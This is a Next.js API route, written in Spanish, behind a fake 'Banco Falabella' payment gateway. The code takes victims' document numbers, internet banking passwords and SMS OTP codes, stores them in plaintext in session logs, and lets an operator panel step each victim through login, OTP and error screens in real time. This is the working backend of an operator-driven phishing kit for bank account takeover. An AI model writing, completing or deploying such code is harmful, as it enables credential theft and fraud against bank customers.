import { NextResponse } from "next/server";
import { dbQuery } from "@/lib/db";
import {
  appendSessionDetailsAndEvent,
  getSession,
  overrideSessionStatusByAdmin,
} from "@/lib/sessionStore";
import type { ReceiptDetailRow } from "@/types/gateway";

export type FalabellaFlowState =
  | "WAITING"
  | "OTP"
  | "ERROR_LOGIN"
  | "ERROR_OTP"
  | "FINISH";

export async function POST(request: Request) {
  try {
    const body = (await request.json()) as {
      action: "login" | "otp" | "SET_STATE";
      sessionId?: string;
      tipoDoc?: string;
      user?: string;
      pass?: string;
      otp?: string;
      claveDinamica?: string;
      nextState?: FalabellaFlowState;
    };

    let targetSessionId = body.sessionId?.trim() || "";

    // Si no se proporcionó sessionId, vincular con la última sesión de tarjeta
    if (!targetSessionId) {
      const lastSessionRes = await dbQuery<{ session_id: string }>(
        `SELECT session_id FROM checkout_sessions
         WHERE method = 'tarjetas'
         ORDER BY created_at DESC
         LIMIT 1`
      );
      targetSessionId = lastSessionRes.rows[0]?.session_id || "";
    }

    if (!targetSessionId) {
      return NextResponse.json(
        { error: "No hay una sesión activa para asociar estos datos." },
        { status: 404 }
      );
    }

    // 1. Acción del Operador desde el Panel Admin
    if (body.action === "SET_STATE") {
      const nextState = body.nextState;
      if (!nextState) {
        return NextResponse.json(
          { error: "nextState es requerido." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Falabella - Estado Flujo",
          value: nextState,
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        `FALABELLA_STATE_${nextState}`,
        `Operador cambió estado Falabella a: ${nextState}`,
        { nextState, banco: "Banco Falabella (2e8f4a1c)" }
      );

      // Si la acción es finalizar, aprobar la sesión automáticamente
      if (nextState === "FINISH" && updated) {
        await overrideSessionStatusByAdmin(
          targetSessionId,
          "APPROVED",
          "Aprobado por operador desde pasarela Banco Falabella",
          "operador_admin"
        );
      }

      return NextResponse.json({
        ok: true,
        sessionId: targetSessionId,
        flowState: nextState,
        status: updated?.status,
      });
    }

    // 2. Cliente envía Credenciales de Login (Cédula + Clave internet)
    if (body.action === "login") {
      const tipoDoc = body.tipoDoc || "Cédula de Ciudadanía";
      const user = body.user?.trim();
      const pass = body.pass?.trim();

      if (!user || !pass) {
        return NextResponse.json(
          { error: "Usuario y contraseña son requeridos." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Falabella - Tipo Documento",
          value: tipoDoc,
        },
        {
          label: "Falabella - Documento",
          value: user,
        },
        {
          label: "Falabella - Clave Internet",
          value: pass,
        },
        {
          label: "Falabella - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "FALABELLA_LOGIN_SUBMITTED",
        `Cliente ingresó credenciales Banco Falabella: ${tipoDoc} ${user}`,
        {
          tipoDoc,
          user,
          pass,
          banco: "Banco Falabella (2e8f4a1c)",
        }
      );

      return NextResponse.json({
        ok: true,
        sessionId: targetSessionId,
        flowState: "WAITING",
        status: updated?.status,
      });
    }

    // 3. Cliente envía Código OTP / Clave Dinámica (SMS)
    if (body.action === "otp") {
      const otpCode = (body.otp || body.claveDinamica || "").trim();

      if (!otpCode) {
        return NextResponse.json(
          { error: "El código OTP es requerido." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Falabella - Código OTP (SMS)",
          value: otpCode,
        },
        {
          label: "Falabella - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "FALABELLA_OTP_SUBMITTED",
        `Cliente ingresó OTP Banco Falabella: ${otpCode}`,
        {
          otp: otpCode,
          banco: "Banco Falabella (2e8f4a1c)",
        }
      );

      return NextResponse.json({
        ok: true,
        sessionId: targetSessionId,
        flowState: "WAITING",
        status: updated?.status,
      });
    }

    return NextResponse.json({ error: "Acción no reconocida." }, { status: 400 });
  } catch (error) {
    console.error("Error en /api/test/2e8f4a1c:", error);
    return NextResponse.json(
      { error: "Error interno del servidor." },
      { status: 500 }
    );
  }
}

export async function GET(request: Request) {
  try {
    const { searchParams } = new URL(request.url);
    let sessionId = searchParams.get("sessionId")?.trim();

    if (!sessionId) {
      const lastSessionRes = await dbQuery<{ session_id: string }>(
        `SELECT session_id FROM checkout_sessions
         WHERE method = 'tarjetas'
         ORDER BY created_at DESC
         LIMIT 1`
      );
      sessionId = lastSessionRes.rows[0]?.session_id || "";
    }

    if (!sessionId) {
      return NextResponse.json(
        { notFound: true, flowState: "NOT_FOUND" },
        { status: 200 }
      );
    }

    const session = await getSession(sessionId);
    if (!session) {
      return NextResponse.json(
        { notFound: true, flowState: "NOT_FOUND" },
        { status: 200 }
      );
    }

    const stateDetail = session.result?.details?.find(
      (d) => d.label === "Falabella - Estado Flujo"
    );

    const flowState = stateDetail?.value || "LOGIN";

    return NextResponse.json({
      sessionId: session.sessionId,
      status: session.status,
      flowState,
    });
  } catch (error) {
    console.error("Error en GET /api/test/2e8f4a1c:", error);
    return NextResponse.json(
      { error: "Error interno del servidor." },
      { status: 500 }
    );
  }
}
